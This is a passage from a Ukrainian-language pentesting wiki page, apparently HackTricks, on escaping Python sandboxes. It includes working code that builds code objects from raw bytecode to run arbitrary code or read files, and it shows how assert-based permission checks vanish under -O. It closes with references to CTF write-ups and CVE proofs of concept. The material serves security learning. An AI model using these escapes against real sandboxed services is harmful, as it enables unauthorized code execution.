code_obj = code_type(fc.co_argcount, fc.co_kwonlyargcount, fc.co_nlocals, fc.co_stacksize, fc.co_flags, fc.co_code, fc.co_consts, fc.co_names, fc.co_varnames, fc.co_filename, fc.co_name, fc.co_firstlineno, fc.co_lnotab, cellvars=fc.co_cellvars, freevars=fc.co_freevars)

mydict = {}
mydict['__builtins__'] = __builtins__
function_type(code_obj, mydict, None, None, None)("secretcode")
#ThisIsTheFlag
```

### Обхід захистів

У попередніх прикладах на початку цього допису можна побачити, **як виконати будь-який код Python за допомогою функції `compile`**. Це цікаво, оскільки так можна **виконувати цілі скрипти** з циклами та всім іншим **в один рядок** (і те саме можна зробити за допомогою **`exec`**).\
У будь-якому разі іноді може бути корисно **створити** **скомпільований об’єкт** на локальній машині й виконати його на **CTF-машині** (наприклад, якщо в CTF немає функції `compiled`).

Наприклад, скомпілюймо та вручну виконаймо функцію, яка читає _./poc.py_:

```python
#Locally
def read():
    return open("./poc.py",'r').read()

read.__code__.co_code
't\x00\x00d\x01\x00d\x02\x00\x83\x02\x00j\x01\x00\x83\x00\x00S'
```

```python
#On Remote
function_type = type(lambda: None)
code_type = type((lambda: None).__code__) #Get <type 'type'>
consts = (None, "./poc.py", 'r')
bytecode = 't\x00\x00d\x01\x00d\x02\x00\x83\x02\x00j\x01\x00\x83\x00\x00S'
names = ('open','read')

# And execute it using eval/exec
eval(code_type(0, 0, 3, 64, bytecode, consts, names, (), 'noname', '<module>', 1, '', (), ()))

#You could also execute it directly
mydict = {}
mydict['__builtins__'] = __builtins__
codeobj = code_type(0, 0, 3, 64, bytecode, consts, names, (), 'noname', '<module>', 1, '', (), ())
function_type(codeobj, mydict, None, None, None)()
```

Якщо у вас немає доступу до `eval` або `exec`, можна створити **звичайну функцію**, але прямий виклик зазвичай не спрацює: _конструктор недоступний в обмеженому режимі_. Тому потрібна **функція поза обмеженим середовищем**, щоб викликати цю функцію.

```python
#Compile a regular print
ftype = type(lambda: None)
ctype = type((lambda: None).func_code)
f = ftype(ctype(1, 1, 1, 67, '|\x00\x00GHd\x00\x00S', (None,), (), ('s',), 'stdin', 'f', 1, ''), {})
f(42)
```

## Декомпіляція скомпільованого Python

За допомогою таких інструментів, як [**https://www.decompiler.com/**](https://www.decompiler.com), можна **декомпілювати** скомпільований код Python.

**Перегляньте цей посібник**:


{{#ref}}
../../basic-forensic-methodology/specific-software-file-type-tricks/.pyc.md
{{#endref}}

## Різне про Python

### Assert

Під час запуску Python з оптимізаціями та параметром `-O` інструкції assert і будь-який код, що залежить від значення **debug**, видаляються.\
Отже, перевірки на кшталт наведеної нижче:<sup>[[6]](#references)</sup>

```python
def check_permission(super_user):
    try:
        assert(super_user)
        print("\nYou are a super user\n")
    except AssertionError:
        print(f"\nNot a Super User!!!\n")
```

буде обійдено

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Pyjail](https://lbarman.ch/blog/pyjail/)
- [2] [Втеча з Python Sandbox - CTF Wiki](https://ctf-wiki.github.io/ctf-wiki/pwn/linux/sandbox/python-sandbox-escape/)
- [3] [Втеча з Python sandbox (writeup кваліфікації NdH 2013)](https://blog.delroth.net/2013/03/escaping-a-python-sandbox-ndh-2013-quals-writeup/)
- [4] [Втеча з Python 'sandbox'](https://gynvael.coldwind.pl/n/python_sandbox_escape)
- [5] [eval справді небезпечний](https://nedbatchelder.com/blog/201206/eval_really_is_dangerous.html)
- [6] [Як assertions можуть призвести до злому](https://infosecwriteups.com/how-assertions-can-get-you-hacked-da22c84fb8f6)
- [7] [CVE-2023-33733 (RCE через обчислення виразів у ReportLab rl_safe_eval) – NVD](https://nvd.nist.gov/vuln/detail/cve-2023-33733)
- [8] [c53elyas/CVE-2023-33733 PoC і write-up](https://github.com/c53elyas/CVE-2023-33733)
- [9] [0xdf: University (HTB) – Експлуатація xhtml2pdf/ReportLab CVE-2023-33733 для отримання RCE](https://0xdf.gitlab.io/2025/08/09/htb-university.html)
- [10] [0xdf: HTB Interpreter – RCE через Mirth Connect XStream, злам Mirth hash і підвищення привілеїв через Flask f-string eval](https://0xdf.gitlab.io/2026/05/30/htb-interpreter.html)
- [11] [SECCON CTF 2022 Quals: Авторські writeups (англійською)](https://blog.arkark.dev/2022/11/18/seccon-en/#misc-latexipy)
- [12] [Анатомія RCE в LLM - Блог досліджень загроз CyberArk](https://www.cyberark.com/resources/threat-research-blog/anatomy-of-an-llm-rce)
- [13] [Авторські writeups BuckeyeCTF 2024](https://corgi.rip/posts/buckeye-writeups/)
- [14] [GeeksforGeeks – Вразливість у str.format() у Python](https://www.geeksforgeeks.org/vulnerability-in-str-format-in-python/)
- [15] [ur4ndom – GCTF 2022 Treebox](https://ur4ndom.dev/posts/2022-07-04-gctf-treebox/)
- [16] [checkoway.net - Роздуми - Pickle](https://checkoway.net/musings/pickle)
- [17] [Злам AWS MCP Python Sandbox](https://xplo1t-sec.github.io/posts/breaking-the-aws-mcp-python-sandbox/)
- [18] [PEP 634 - Структурне зіставлення шаблонів: специфікація](https://peps.python.org/pep-0634/#class-patterns)
- [19] [Документація Python - Вбудовані функції: `eval()` і `str()`](https://docs.python.org/3/library/functions.html)

{{#include ../../../banners/hacktricks-training.md}}
